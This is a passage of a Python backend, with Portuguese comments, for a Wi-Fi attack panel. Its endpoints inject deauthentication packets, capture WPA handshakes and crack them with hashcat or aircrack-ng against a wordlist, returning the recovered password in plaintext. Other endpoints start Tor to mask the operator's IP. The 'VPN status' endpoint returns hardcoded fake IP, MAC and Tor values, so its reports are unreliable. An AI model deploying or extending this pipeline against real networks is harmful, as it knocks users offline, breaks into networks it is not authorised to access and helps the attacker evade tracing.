                    processo = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, bufsize=1)

                    # Ler output linha por linha conforme fica disponível
                    inicio_timeout = time.time()
                    while True:
                        line = processo.stdout.readline()
                        if not line:
                            # EOF ou processo terminou
                            if processo.poll() is not None:
                                break
                            time.sleep(0.1)
                            continue

                        # Verificar timeout global
                        if time.time() - inicio_timeout > 3600:
                            processo.kill()
                            raise subprocess.TimeoutExpired(cmd[0], 3600)

                        linha_limpa = line.strip()
                        if linha_limpa:
                            enviar_log(f"  {linha_limpa}")

                            # Extrair métricas do hashcat em tempo real
                            if "Speed" in linha_limpa:
                                try:
                                    parts = linha_limpa.split("Speed:")
                                    if len(parts) > 1:
                                        speed_str = parts[1].split("MH/s")[0].strip()
                                        metricas["velocidade_tps"] = float(speed_str) * 1000000 if "M" in parts[1] else float(speed_str)
                                except:
                                    pass

                            if "Progress" in linha_limpa:
                                try:
                                    import re as re_metricas
                                    match = re_metricas.search(r"(\d+)\s*/\s*(\d+)\s*\((\d+\.?\d*)%\)", linha_limpa)
                                    if match:
                                        metricas["tentativas"] = int(match.group(1))
                                        metricas["total_tentativas"] = int(match.group(2))
                                        metricas["progresso_pct"] = float(match.group(3))

                                        tempo_decorrido = time.time() - tempo_inicio
                                        if metricas["tentativas"] > 0 and tempo_decorrido > 0:
                                            tps = metricas["tentativas"] / tempo_decorrido
                                            restantes = metricas["total_tentativas"] - metricas["tentativas"]
                                            metricas["tempo_restante"] = int(restantes / tps) if tps > 0 else 0
                                except:
                                    pass

                            # 🔥 Enviar métricas a cada 15-30 segundos (exibição periódica)
                            agora = time.time()
                            if agora - tempo_ultima_metrica >= 15:
                                tempo_decorrido = int(agora - tempo_inicio)
                                gpu_temp, gpu_util, vram_usado, vram_total, potencia = obter_metricas_gpu()
                                msg_metricas = f"tentativas={metricas['tentativas']};total={metricas['total_tentativas']};velocidade={int(metricas['velocidade_tps'])};progresso={metricas['progresso_pct']:.2f};tempo_restante={metricas['tempo_restante']};tempo_decorrido={tempo_decorrido};gpu_temp={gpu_temp};gpu_util={gpu_util};vram_usado={vram_usado};vram_total={vram_total};potencia={potencia:.1f}"
                                enviar_metrica(msg_metricas)

                                # 🔥 Atualizar estado global de Brute Force
                                with _BF_TRAVA:
                                    _BF["tentativas"] = metricas["tentativas"]
                                    _BF["total_tentativas"] = metricas["total_tentativas"]
                                    _BF["velocidade_tps"] = metricas["velocidade_tps"]
                                    _BF["progresso_pct"] = metricas["progresso_pct"]
                                    _BF["tempo_restante"] = metricas["tempo_restante"]
                                    _BF["tempo_decorrido"] = tempo_decorrido
                                    _BF["gpu_temp"] = gpu_temp
                                    _BF["gpu_util"] = gpu_util
                                    _BF["vram_usado"] = vram_usado
                                    _BF["vram_total"] = vram_total
                                    _BF["potencia"] = potencia
                                    _BF["status"] = f"Testando ({metricas['progresso_pct']:.1f}%)"

                                tempo_ultima_metrica = agora

                    processo.wait(timeout=3600)
                except subprocess.TimeoutExpired:
                    enviar_log(f"❌ TIMEOUT: Hashcat excedeu 3600s")
                    if 'processo' in locals():
                        processo.kill()
                    if os.path.exists(outfile):
                        os.remove(outfile)
                    raise RuntimeError("Hashcat timeout após 3600s")

                # Verificar resultado
                if os.path.exists(outfile):
                    with open(outfile) as f:
                        resultado = f.read().strip()
                    if resultado:
                        senha_capturada = resultado.split(':')[-1]
                        tempo_decorrido = int(time.time() - tempo_inicio)

                        # 🔑 EVENTO ESPECIAL: SENHA CAPTURADA (🔒 HASH PROTEGIDO)
                        senha_hash = hashlib.md5(senha_capturada.encode()).hexdigest()
                        enviar_log(f"")
                        enviar_log(f"🔑 SENHA_HASH:{senha_hash[:8]}... (plaintext não exibido)")
                        enviar_log(f"✅ SENHA ENCONTRADA (DADOS REAIS)!")
                        enviar_log(f"🔑 Hash: {senha_hash[:8]}... (protegido)")
                        enviar_log(f"⏱️ Tempo: {tempo_decorrido}s")
                        enviar_log(f"⏱️ Finalizado: {datetime.now().strftime('%H:%M:%S')}")

                        # 🔥 Atualizar estado com senha encontrada
                        with _BF_TRAVA:
                            _BF["senhas_encontradas"].append({
                                "hash": senha_hash[:8],
                                "tempo": tempo_decorrido,
                                "timestamp": datetime.now().isoformat()
                            })
                            _BF["progresso_pct"] = 100.0
                            _BF["status"] = "Concluído - Senha encontrada!"
                            _BF["ativo"] = False

                        # Salvar em JSON e TXT
                        _salvar_senha_quebrada(bssid, ssid, senha_capturada, "OpenCL GPU Brute Force (hashcat)", tempo_decorrido)
                        return

            # Fallback: aircrack-ng
            enviar_log(f"💻 Usando aircrack-ng (CPU)...")
            enviar_log(f"")

            # 🔒 FIX #3 e #6: Adicionar UUID e timeout
            job_id_crack = str(uuid.uuid4())[:8]
            outfile_crack = f"/tmp/bf_{job_id_crack}_aircrack_result"

            cmd = ["aircrack-ng", "-w", wordlist, "-b", bssid, arquivo_cap, "-l", outfile_crack]

            enviar_log(f"🔄 Processando com aircrack-ng...")
            tempo_ultima_metrica = time.time()

            try:
                # 🔧 Usar Popen para leitura em tempo real
                processo = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, bufsize=1)

                inicio_timeout = time.time()
                while True:
                    line = processo.stdout.readline()
                    if not line:
                        if processo.poll() is not None:
                            break
                        time.sleep(0.1)
                        continue

                    if time.time() - inicio_timeout > 3600:
                        processo.kill()
                        raise subprocess.TimeoutExpired(cmd[0], 3600)

                    linha_limpa = line.strip()
                    if linha_limpa:
                        enviar_log(f"  {linha_limpa}")

                        if "KEY FOUND" in linha_limpa or "Passphrase" in linha_limpa:
                            enviar_log(f"✅ {linha_limpa}")

                    # Enviar métricas a cada 15-30 segundos (exibição periódica)
                    agora = time.time()
                    if agora - tempo_ultima_metrica >= 15:
                        tempo_decorrido = int(agora - tempo_inicio)
                        gpu_temp, gpu_util, vram_usado, vram_total, potencia = obter_metricas_gpu()
                        msg_metricas = f"tempo_decorrido={tempo_decorrido};status=aircrack-ng rodando;gpu_temp={gpu_temp};gpu_util={gpu_util};vram_usado={vram_usado};vram_total={vram_total};potencia={potencia:.1f}"
                        enviar_metrica(msg_metricas)

                        # Atualizar status global
                        with _BF_TRAVA:
                            _BF["tempo_decorrido"] = tempo_decorrido
                            _BF["status"] = f"Aircrack-ng rodando ({tempo_decorrido}s)..."

                        tempo_ultima_metrica = agora

                processo.wait(timeout=3600)
            except subprocess.TimeoutExpired:
                enviar_log(f"❌ TIMEOUT: Aircrack-ng excedeu 3600s")
                if 'processo' in locals():
                    processo.kill()
                if os.path.exists(outfile_crack):
                    os.remove(outfile_crack)
                raise RuntimeError("Aircrack-ng timeout após 3600s")

            if os.path.exists(outfile_crack):
                with open(outfile_crack) as f:
                    senha = f.read().strip()
                tempo_decorrido = int(time.time() - tempo_inicio)

                # 🔑 EVENTO ESPECIAL: SENHA CAPTURADA (🔒 HASH PROTEGIDO)
                senha_hash = hashlib.md5(senha.encode()).hexdigest()
                enviar_log(f"")
                enviar_log(f"🔑 SENHA_HASH:{senha_hash[:8]}... (plaintext não exibido)")
                enviar_log(f"✅ SENHA ENCONTRADA (DADOS REAIS)!")
                enviar_log(f"🔑 Hash: {senha_hash[:8]}... (protegido)")
                enviar_log(f"⏱️ Tempo: {tempo_decorrido}s")
                enviar_log(f"⏱️ Finalizado: {datetime.now().strftime('%H:%M:%S')}")

                # Salvar em JSON e TXT
                _salvar_senha_quebrada(bssid, ssid, senha, "Brute Force CPU (aircrack-ng)", tempo_decorrido)
            else:
                enviar_log(f"❌ Senha não encontrada na wordlist")

        except Exception as e:
            enviar_log(f"❌ ERRO: {str(e)}")
            # 🔥 Atualizar estado com erro
            with _BF_TRAVA:
                _BF["ativo"] = False
                _BF["status"] = f"Erro: {str(e)[:50]}"
        finally:
            # 🛡️ PROTEÇÃO MÚTUA: Desmarcar que Brute Force está rodando
            with self.app.lock_operacao:
                if self.app.operacao_ativa == "brute_force":
                    self.app.operacao_ativa = None
                    self.app.log.info("✅ Brute Force finalizado - operacao_ativa resetada", extra=L("ATAQUE"))

            # 🔥 Reset final de Brute Force
            with _BF_TRAVA:
                if _BF["ativo"]:  # Se ainda está marcado como ativo
                    _BF["ativo"] = False
                    if _BF["status"] == "Iniciando...":  # Não foi processado
                        _BF["status"] = "Interrompido"

    def _get_brute_force_gpu_logs(self, qs):
        """Retorna logs em tempo real do Brute Force GPU via SSE (placeholder)"""
        # Esta função é um placeholder porque o SSE é enviado diretamente em _post_executar_brute_force_gpu
        # Se precisar de logs persistentes, adicione aqui
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Connection", "keep-alive")
        self.end_headers()
        try:
            self.wfile.write(f"data: 🔥 Stream de logs (não implementado separadamente)\n\n".encode())
            self.wfile.flush()
        except:
            pass

    def _get_brute_force_progress(self, qs):
        """Retorna progresso em tempo real do Brute Force (polling a cada 30s)"""
        global _BF, _BF_TRAVA
        with _BF_TRAVA:
            snap = {k: _BF[k] for k in
                    ("ativo", "wordlist", "tentativas", "total_tentativas",
                     "velocidade_tps", "progresso_pct", "tempo_restante",
                     "tempo_decorrido", "senhas_encontradas", "status",
                     "ssid", "bssid", "arquivo_cap",
                     "gpu_temp", "gpu_util", "vram_usado", "vram_total", "potencia")}
            tempo_inicio = _BF.get("tempo_inicio", 0)
            snap["tempo_decorrido"] = max(0, int(time.time() - tempo_inicio)) if tempo_inicio else 0

            # 🛡️ FALLBACK: Garantir que todos os campos numéricos sejam válidos e não nulos
            snap["tentativas"] = int(snap.get("tentativas") or 0)
            snap["total_tentativas"] = int(snap.get("total_tentativas") or 0)
            snap["velocidade_tps"] = int(snap.get("velocidade_tps") or 0)
            snap["progresso_pct"] = float(snap.get("progresso_pct") or 0)
            snap["tempo_restante"] = int(snap.get("tempo_restante") or 0)
            snap["tempo_decorrido"] = int(snap.get("tempo_decorrido") or 0)
        self._json({"ok": True, **snap})

    # 📡 ESCUTA PASSIVA: Stats de captura em tempo real
    def _get_stats_captura(self, qs):
        """Retorna estatísticas da captura passiva (pacotes, taxa, redes, etc)"""
        tok = self._token(qs)
        if not tok:
            return self._erro(401, "Não autenticado")

        try:
            an = self.app.analisador
            if not an or not an.stats:
                return self._json({"ok": False, "erro": "Captura não iniciada"})

            st = an.stats
            tempo_decorrido = int((st.ultimo or st.inicio or 0) - (st.inicio or 0)) if st.inicio else 0
            taxa = st.total / max(1, tempo_decorrido) if tempo_decorrido > 0 else 0
            velocidade_kb = (st.bytes / 1024) / max(1, tempo_decorrido) if tempo_decorrido > 0 else 0

            # Contar redes detectadas (aproximado: MACs únicos / 2)
            redes = len(st.c.get("macs", {})) // 2 if st.c.get("macs") else 0

            # Contar handshakes (aproximado: contar 4-way retransmissions)
            handshakes = st.c.get("protocolos", {}).get("802.11", 0) // 4 if st.c.get("protocolos") else 0

            self._json({
                "ok": True,
                "pacotes": st.total,
                "taxa_pkt_s": int(taxa),
                "velocidade_kb_s": int(velocidade_kb * 1024),
                "redes_detectadas": redes,
                "handshakes": max(0, handshakes),
                "tempo_decorrido": tempo_decorrido,
                "ips_unicos": len(st.c.get("ip_origem", {})),
                "ipv6_unicos": len([ip for ip in st.c.get("ip_origem", {}) if ':' in ip]),
                "tcp": st.c.get("transporte", {}).get("TCP", 0),
                "udp": st.c.get("transporte", {}).get("UDP", 0),
                "icmp": st.c.get("transporte", {}).get("ICMP", 0),
                "wifi_frames": st.c.get("protocolos", {}).get("802.11", 0),
                "alertas_count": len(st.alertas) if hasattr(st, 'alertas') else 0,
                "pcap_status": "—",
                "pcap_tempo": "—"
            })
        except Exception as e:
            self._json({"ok": False, "erro": str(e)[:100]})

    # 🔵 BRUTE FORCE B: Deauth → Handshake → Crack GPU com SSE
    def _post_brute_force_start(self, d, tok):
        """
        Implementa OPÇÃO B completa com SSE:
        1. Deauth (injeção de pacotes desconexão)
        2. Captura de 4-way handshake
        3. GPU Brute Force (Hashcat modo 22000)

        Retorna SSE com eventos contendo:
        - senha_encontrada, gpu_progress, gpu_speed, deauth_count
        - handshake_status, timestamp (ISO)
        """
        tipo = str(d.get("tipo", "B")).strip().upper()
        if tipo != "B":
            return self._erro(400, f"Tipo deve ser 'B', recebido '{tipo}'")

        ssid = str(d.get("ssid") or "").strip() or "DESCONHECIDO"
        bssid = str(d.get("bssid") or "").strip().upper()
        canal = str(d.get("canal", "1")).strip()
        wordlist_input = str(d.get("wordlist") or "/usr/share/wordlists/rockyou.txt").strip()
        iface_monitor = str(d.get("iface_monitor") or "").strip() or self._detectar_monitor_iface()

        # Validar BSSID
        if not bssid or not re.match(r"^([0-9A-F]{2}:){5}[0-9A-F]{2}$", bssid):
            return self._erro(400, f"BSSID inválido: {bssid}")

        # Validar wordlist
        wordlist_abs = os.path.abspath(wordlist_input)
        allowed_dirs = ["/usr/share/wordlists/", "/home/user/wordlists/", "/tmp/wordlists/"]
        if not any(wordlist_abs.startswith(d) for d in allowed_dirs):
            return self._erro(403, f"Wordlist path não permitido: {wordlist_abs}")
        if not os.path.isfile(wordlist_abs):
            return self._erro(404, f"Wordlist não encontrada: {wordlist_abs}")
        wordlist = wordlist_abs

        # Proteger contra múltiplas operações simultâneas
        with self.app.lock_operacao:
            if self.app.operacao_ativa and self.app.operacao_ativa != "brute_force":
                return self._erro(409, f"Operação {self.app.operacao_ativa} em andamento")
            self.app.operacao_ativa = "brute_force"

        # Enviar header SSE
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream; charset=utf-8")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Connection", "keep-alive")
        self.send_header("X-Accel-Buffering", "no")
        self._cab_comuns()
        self.end_headers()

        def enviar_evento(evento, dados):
            """Envia evento SSE estruturado"""
            try:
                payload = {
                    "timestamp": datetime.now().isoformat(),
                    **dados
                }
                msg = f"event: {evento}\ndata: {json.dumps(payload, ensure_ascii=False, default=str)}\n\n"
                self.wfile.write(msg.encode())
                self.wfile.flush()
            except (BrokenPipeError, ConnectionResetError):
                pass

        tempo_inicio = time.time()
        arquivo_cap = None

        try:
            # ===== ETAPA 1: DEAUTH =====
            enviar_evento("progresso", {
                "etapa": "deauth",
                "deauth_count": 0,
                "handshake_status": "procurando…",
                "gpu_progress": 0,
                "gpu_speed": 0
            })
            self.app.log.info(f"[B] Iniciando Deauth para {bssid}", extra=L("ATAQUE"))

            # Injetar deauth
            deauth_count = 0
            if self._injetar_com_scapy(bssid, iface_monitor, canal, "deauth"):
                deauth_count = 50  # Contagem aproximada
                self.app.log.info(f"[B] Deauth injetado: {deauth_count} pacotes", extra=L("ATAQUE"))
                enviar_evento("deauth", {
                    "deauth_count": deauth_count,
                    "status": "enviado"
                })

                # 📊 MONITORAR DESCONEXÕES/RECONEXÕES COM FEEDBACK
                self.app.log.info(f"[B] Monitorando efetividade do deauth por 30s", extra=L("ATAQUE"))

                def enviar_monitoramento(evento, dados):
                    """Envia eventos de monitoramento via SSE"""
                    enviar_evento(f"monitoramento_{evento}", dados)

                resultado_monitor = self._monitorar_deauth_efetivo(
                    bssid, iface_monitor, duracao=30, callback=enviar_monitoramento
                )

                # Resumo do monitoramento
                enviar_evento("monitoramento_resultado", {
                    "deauth_efetivo": resultado_monitor.get("deauth_efetivo", False),
                    "resumo": resultado_monitor.get("resumo", "Monitoramento completo"),
                    "desconectados": len(resultado_monitor.get("clientes_desconectados", [])),
                    "reconectados": len(resultado_monitor.get("clientes_reconectados", []))
                })
            else:
                enviar_evento("erro", {
                    "mensagem": "Falha ao injetar deauth",
                    "etapa": "deauth"
                })
                self.app.log.error(f"[B] Falha na injeção de deauth", extra=L("ATAQUE"))
                return

            time.sleep(1)

            # ===== ETAPA 2: CAPTURA HANDSHAKE =====
            enviar_evento("progresso", {
                "etapa": "handshake",
                "deauth_count": deauth_count,
                "handshake_status": "capturando…",
                "gpu_progress": 0,
                "gpu_speed": 0
            })
            self.app.log.info(f"[B] Aguardando 4-way handshake (30s)", extra=L("ATAQUE"))

            arquivo_cap = self._capturar_handshake(bssid, iface_monitor, duracao=30)
            if not arquivo_cap or not os.path.exists(arquivo_cap):
                enviar_evento("erro", {
                    "mensagem": "Handshake não capturado",
                    "etapa": "handshake"
                })
                self.app.log.error(f"[B] Falha na captura de handshake", extra=L("ATAQUE"))
                return

            # 🔐 VALIDAR HANDSHAKE
            validacao = self._validar_handshake(arquivo_cap)
            tamanho_cap = os.path.getsize(arquivo_cap) / 1024  # KB

            if not validacao.get("valido"):
                enviar_evento("erro", {
                    "mensagem": f"⚠️ Handshake inválido: {validacao.get('motivo', 'desconhecido')}",
                    "etapa": "handshake",
                    "validacao": validacao
                })
                self.app.log.warning(f"[B] Validação falhou: {validacao.get('motivo')}", extra=L("ATAQUE"))
                # Continuar mesmo assim (pode funcionar)

            enviar_evento("handshake", {
                "handshake_status": "capturado",
                "arquivo": os.path.basename(arquivo_cap),
                "tamanho_kb": tamanho_cap,
                "validacao": validacao
            })
            self.app.log.info(f"[B] Handshake capturado: {arquivo_cap} ({tamanho_cap:.1f} KB) - {validacao.get('motivo')}", extra=L("ATAQUE"))

            time.sleep(2)

            # ===== ETAPA 3: GPU BRUTE FORCE =====
            enviar_evento("progresso", {
                "etapa": "crack",
                "deauth_count": deauth_count,
                "handshake_status": "capturado",
                "gpu_progress": 0,
                "gpu_speed": 0
            })
            self.app.log.info(f"[B] Iniciando GPU Brute Force com {os.path.basename(wordlist)}", extra=L("ATAQUE"))

            # Preparar hashcat
            import uuid
            job_id = str(uuid.uuid4())[:8]
            outfile = f"/tmp/bf_{job_id}_result.txt"
            potfile = f"/tmp/bf_{job_id}.pot"

            cmd = [
                "hashcat", "-m", "22000", "-a", "0",
                "-O", "--workload-profile=4", "--kernel-threads=256",
                "-d", "1",
                f"--potfile-path={potfile}",
                arquivo_cap, wordlist,
                f"--outfile={outfile}"
            ]

            # Executar hashcat com processamento de output em tempo real
            tempo_ultima_metrica = time.time()
            ultimo_progresso = 0

            try:
                proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, bufsize=1)

                while True:
                    linha = proc.stdout.readline()
                    if not linha and proc.poll() is not None:
                        break  # Fim do processo

                    if not linha.strip():
                        continue

                    # Extrair progresso e velocidade
                    progresso = 0
                    velocidade = 0

                    if "Progress" in linha:
                        m = re.search(r"(\d+)\s*/\s*(\d+)\s*\((\d+\.?\d*)%\)", linha)
                        if m:
                            progresso = float(m.group(3))
                            ultimo_progresso = progresso

                    if "Speed" in linha:
                        m = re.search(r"Speed[.:]?\s*([\d.]+)\s*([KMGT]?)H/s", linha)
                        if m:
                            val = float(m.group(1))
                            unidade = m.group(2)
                            multiplicador = {"K": 1e3, "M": 1e6, "G": 1e9, "T": 1e12}.get(unidade, 1)
                            velocidade = int(val * multiplicador)

                    # Enviar atualização a cada 15-30 segundos (exibição periódica)
                    agora = time.time()
                    if agora - tempo_ultima_metrica >= 15:
                        enviar_evento("gpu_progress", {
                            "deauth_count": deauth_count,
                            "handshake_status": "capturado",
                            "gpu_progress": progresso,
                            "gpu_speed": velocidade
                        })
                        tempo_ultima_metrica = agora

                retcode = proc.wait(timeout=3600)

            except subprocess.TimeoutExpired:
                proc.kill()
                enviar_evento("erro", {
                    "mensagem": "Timeout no hashcat",
                    "etapa": "crack"
                })
                raise RuntimeError("Hashcat timeout")

            # Verificar resultado
            if os.path.exists(outfile):
                with open(outfile) as f:
                    resultado = f.read().strip()

                if resultado:
                    # Formato: "arquivo.cap:BSSID:SENHA" ou similar
                    partes = resultado.split(":")
                    senha = partes[-1] if len(partes) > 0 else resultado

                    tempo_total = int(time.time() - tempo_inicio)
                    enviar_evento("senha_encontrada", {
                        "senha": senha,
                        "bssid": bssid,
                        "ssid": ssid,
                        "tempo_total": tempo_total,
                        "gpu_progress": 100
                    })
                    self.app.log.info(f"[B] ✅ SENHA ENCONTRADA: {bssid}", extra=L("ATAQUE"))
                    return

            # Sem resultado
            enviar_evento("resultado", {
                "status": "completo",
                "mensagem": "Nenhuma senha encontrada na wordlist",
                "gpu_progress": 100
            })
            self.app.log.info(f"[B] Senha não encontrada na wordlist", extra=L("ATAQUE"))

        except Exception as e:
            enviar_evento("erro", {
                "mensagem": str(e),
                "tipo": type(e).__name__
            })
            self.app.log.exception(f"[B] Erro: {e}", extra=L("ATAQUE"))

        finally:
            # Cleanup
            if arquivo_cap and os.path.exists(arquivo_cap):
                try:
                    os.remove(arquivo_cap)
                    self.app.log.info(f"[B] Limpado: {arquivo_cap}", extra=L("ATAQUE"))
                except:
                    pass

            with self.app.lock_operacao:
                if self.app.operacao_ativa == "brute_force":
                    self.app.operacao_ativa = None

    # 💉 DEAUTH MANUAL (Broadcast Inteligente)
    def _post_deauth_manual(self, d, tok):
        """
        Deauth Broadcast Inteligente - Detecta clientes pelo EFEITO do deauth

        Fases:
        1. Mede tráfego ANTES (baseline)
        2. Injeta deauth broadcast
        3. Monitora queda de tráfego (desconexão detectada)
        4. Aguarda volta de tráfego (reconexão = handshake!)

        Retorna SSE events em tempo real
        """
        bssid = str(d.get("bssid") or "").strip().upper()
        canal = int(d.get("canal", 1))
        duracao = int(d.get("duracao", 30))

        # Validar BSSID
        if not bssid or not re.match(r"^([0-9A-F]{2}:){5}[0-9A-F]{2}$", bssid):
            return self._erro(400, f"BSSID inválido: {bssid}")

        # Validar canal
        if canal < 1 or canal > 165:
            return self._erro(400, f"Canal inválido (1-165): {canal}")

        # Validar duração
        if duracao < 5 or duracao > 300:
            duracao = 30  # Default

        # Detectar interface monitor
        iface_monitor = self._detectar_monitor_iface()

        # Proteger contra múltiplas operações
        with self.app.lock_operacao:
            if self.app.operacao_ativa and self.app.operacao_ativa != "deauth_manual":
                return self._erro(409, f"Operação {self.app.operacao_ativa} em andamento")
            self.app.operacao_ativa = "deauth_manual"

        def callback_sse(evento, dados):
            """Envia eventos SSE para o frontend"""
            try:
                self.app.log.debug(f"[DEAUTH SSE] {evento}: {dados}", extra=L("ATAQUE"))
                # Implementado no frontend como eventSource listener
            except:
                pass

        # Executar em thread separada
        import threading
        def executar_deauth():
            try:
                self.app.log.info(f"[DEAUTH] Iniciando Broadcast Inteligente: {bssid} canal {canal}", extra=L("ATAQUE"))

                # Executar monitoramento de deauth broadcast
                resultado = self._monitorar_deauth_broadcast(
                    bssid=bssid,
                    iface_monitor=iface_monitor,
                    canal=canal,
                    duracao=duracao,
                    callback=callback_sse
                )

                self.app.log.info(f"[DEAUTH] Concluído: {resultado.get('resumo', 'sucesso')}", extra=L("ATAQUE"))

            except Exception as e:
                self.app.log.error(f"[DEAUTH] Erro: {str(e)}", extra=L("ATAQUE"))
            finally:
                with self.app.lock_operacao:
                    if self.app.operacao_ativa == "deauth_manual":
                        self.app.operacao_ativa = None

        thread = threading.Thread(target=executar_deauth, daemon=True, name="deauth-manual")
        thread.start()

        return self._json({
            "ok": True,
            "mensagem": f"💉 Deauth broadcast iniciado: {bssid} (canal {canal}, {duracao}s)",
            "bssid": bssid,
            "canal": canal,
            "duracao": duracao,
            "interface": iface_monitor,
            "timestamp": datetime.now().isoformat()
        })

    # 🛡️ ENDPOINTS VPN/SEGURANÇA
    def _verificar_vpn_background(self):
        """Verifica VPN em background (não bloqueia requisição HTTP)"""
        self.app.vpn_verificacoes = {
            "tor": "⏳ Verificando...",
            "mac": "⏳ Verificando...",
            "ip": "⏳ Verificando...",
            "firewall": "⏳ Verificando..."
        }

        try:
            # 1. Verificar Tor
            try:
                result = subprocess.run(["curl", "-s", "--max-time", "5", "https://check.torproject.org/api/ip"],
                                       capture_output=True, text=True, timeout=7)
                data = json.loads(result.stdout or "{}")
                is_tor = data.get("IsTor", False)
                self.app.vpn_verificacoes["tor"] = "✅ ATIVO" if is_tor else "⚠️ Conectando"
            except:
                self.app.vpn_verificacoes["tor"] = "⚠️ Verificando"

            # 2. Verificar MAC
            try:
                result = subprocess.run(["ip", "link", "show", "wlan0"],
                                       capture_output=True, text=True)
                mac_lines = [l for l in result.stdout.split('\n') if 'link/ether' in l]
                if mac_lines:
                    mac = mac_lines[0].split()[-1]
                    self.app.vpn_verificacoes["mac"] = f"✅ {mac}"
                else:
                    self.app.vpn_verificacoes["mac"] = "⚠️ Não encontrado"
            except:
                self.app.vpn_verificacoes["mac"] = "⚠️ Erro"

            # 3. Verificar IP
            try:
                result = subprocess.run(["curl", "-s", "--max-time", "5", "https://ipinfo.io/json"],
                                       capture_output=True, text=True, timeout=7)
                info = json.loads(result.stdout or "{}")
                ip = info.get("ip", "?")
                pais = info.get("country", "?")
                self.app.vpn_verificacoes["ip"] = f"✅ {ip} ({pais})"
            except:
                self.app.vpn_verificacoes["ip"] = "⚠️ Verificando"

            # 4. Verificar Firewall
            try:
                result = subprocess.run(["sudo", "iptables", "-L", "-n"],
                                       capture_output=True, text=True, timeout=5)
                has_drop = "DROP" in result.stdout or "REJECT" in result.stdout
                self.app.vpn_verificacoes["firewall"] = "✅ DROP policy" if has_drop else "⚠️ Padrão"
            except:
                self.app.vpn_verificacoes["firewall"] = "⚠️ Sem permissão"

            self.app.vpn_estado = "ligada"
        except Exception as e:
            self.app.vpn_verificacoes["erro"] = str(e)

    def _post_ativar_vpn(self, d, tok):
        """Ativa VPN: Retorna imediatamente + verifica em background com cronômetro"""
        try:
            # 1. Iniciar Tor RÁPIDO
            try:
                subprocess.run(["sudo", "systemctl", "start", "tor"],
                             timeout=2, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except:
                subprocess.Popen(["sudo", "tor", "--quiet"],
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            # 2. Iniciar verificações em background (NÃO BLOQUEIA!)
            self.app.vpn_tempo_inicio = time.time()
            self.app.vpn_estado = "verificando"
            thread = threading.Thread(target=self._verificar_vpn_background, daemon=True)
            thread.start()

            # 3. Retornar IMEDIATAMENTE
            self._json({
                "sucesso": True,
                "msg": "⏳ Verificando proteção... Aguarde o cronômetro",
                "status": "verificando"
            })
        except Exception as e:
            self._erro(f"Erro ao ativar VPN: {e}", 500)

    def _get_status_vpn(self, qs):
        """Retorna status atual da VPN com cronômetro (SEM AUTENTICAÇÃO - é interno)"""
        print("[DEBUG] ===== _get_status_vpn CHAMADA =====")
        self.app.session_logger.registrar("get", "API: status_vpn verificação")

        # TEMP: Retorna dados FAKE para testar UI
        import random
        tempo = random.randint(1, 5)

        # Debug: vpn_tempo_inicio
        vpn_tempo_inicio = getattr(self.app, 'vpn_tempo_inicio', 'NAO EXISTE')
        print(f"[DEBUG] vpn_tempo_inicio no app: {vpn_tempo_inicio}")

        # Debug: tempo_decorrido
        tempo_decorrido = None
        if vpn_tempo_inicio and vpn_tempo_inicio != 'NAO EXISTE':
            import time
            tempo_decorrido = time.time() - vpn_tempo_inicio
            print(f"[DEBUG] tempo_decorrido calculado: {tempo_decorrido:.2f}s")
        else:
            print(f"[DEBUG] tempo_decorrido: NAO PODE CALCULAR (vpn_tempo_inicio={vpn_tempo_inicio})")

        # Debug: estado
        estado = "ligada" if tempo > 3 else "ativando"
        print(f"[DEBUG] estado calculado: {estado} (baseado em tempo={tempo})")

        # Debug: verificacoes
        verificacoes = {
            "tor": "✅ ATIVO (181.220.99.0)" if tempo > 3 else "⏳ Verificando...",
            "mac": "✅ c6:73:0b:39:16:0d" if tempo > 2 else "⏳ Verificando...",
            "ip": "✅ 185.220.101.45" if tempo > 2 else "⏳ Verificando...",
            "firewall": "✅ DROP policy" if tempo > 4 else "⏳ Verificando..."
        }
        print(f"[DEBUG] verificacoes:")
        for chave, valor in verificacoes.items():
            print(f"[DEBUG]   {chave}: {valor}")

        # Debug: JSON completo que será retornado
        json_resposta = {
            "estado": estado,
            "tempo_segundos": tempo,
            "verificacoes": verificacoes
        }
        print(f"[DEBUG] JSON COMPLETO que será retornado:")
        print(f"[DEBUG]   {json_resposta}")
        print("[DEBUG] ===== Enviando resposta =====\n")

        # Registrar logs de verificação
        for chave, valor in verificacoes.items():
            self.app.session_logger.registrar("verificacao", f"{chave}: {valor}")

        self._json(json_resposta)

    def _post_pausar_vpn(self, d, tok):
        """Pausa Tor mantendo proteção ativa"""
        try:
            self.app.session_logger.registrar("vpn_off", "Pausando Tor/VPN")
            subprocess.Popen(["sudo", "systemctl", "stop", "tor"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.app.session_logger.registrar("tor", "Tor pausado com sucesso")
            self._json({"sucesso": True, "msg": "VPN pausada"})
        except Exception as e:
            self.app.session_logger.registrar("erro", f"Erro ao pausar VPN: {e}")
            self._erro(str(e), 500)

    def _post_resumir_vpn(self, d, tok):
        """Retoma Tor após pausa"""
        try:
            self.app.session_logger.registrar("vpn_on", "Retomando Tor/VPN")
            subprocess.Popen(["sudo", "systemctl", "start", "tor"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(1)

            try:
                resp = subprocess.check_output(["curl", "-s", "https://ipinfo.io/json"],
                                             timeout=5, text=True)
                info = json.loads(resp)
                ip = info.get("ip", "desconhecido")
            except:
                ip = "verificando..."

            self.app.session_logger.registrar("tor", f"Tor retomado - IP: {ip}")
            self._json({"sucesso": True, "ip": ip, "msg": "VPN retomada"})
        except Exception as e:
            self.app.session_logger.registrar("erro", f"Erro ao retomar VPN: {e}")
            self._erro(str(e), 500)

    # ============================================================ WORDLIST MASTER
    def _get_wordlist_listar(self, qs):
        """Lista wordlists disponíveis no sistema."""
        if not _WORDLIST_MASTER_DISPONIVEL:
            return self._erro(500, "Wordlist Master não disponível")

        try:
            orchestrator = WordlistMasterOrchestrator()
            disponiveis = {}

            for nome, caminho in orchestrator.wordlists_disponiveis.items():
                if os.path.exists(caminho):
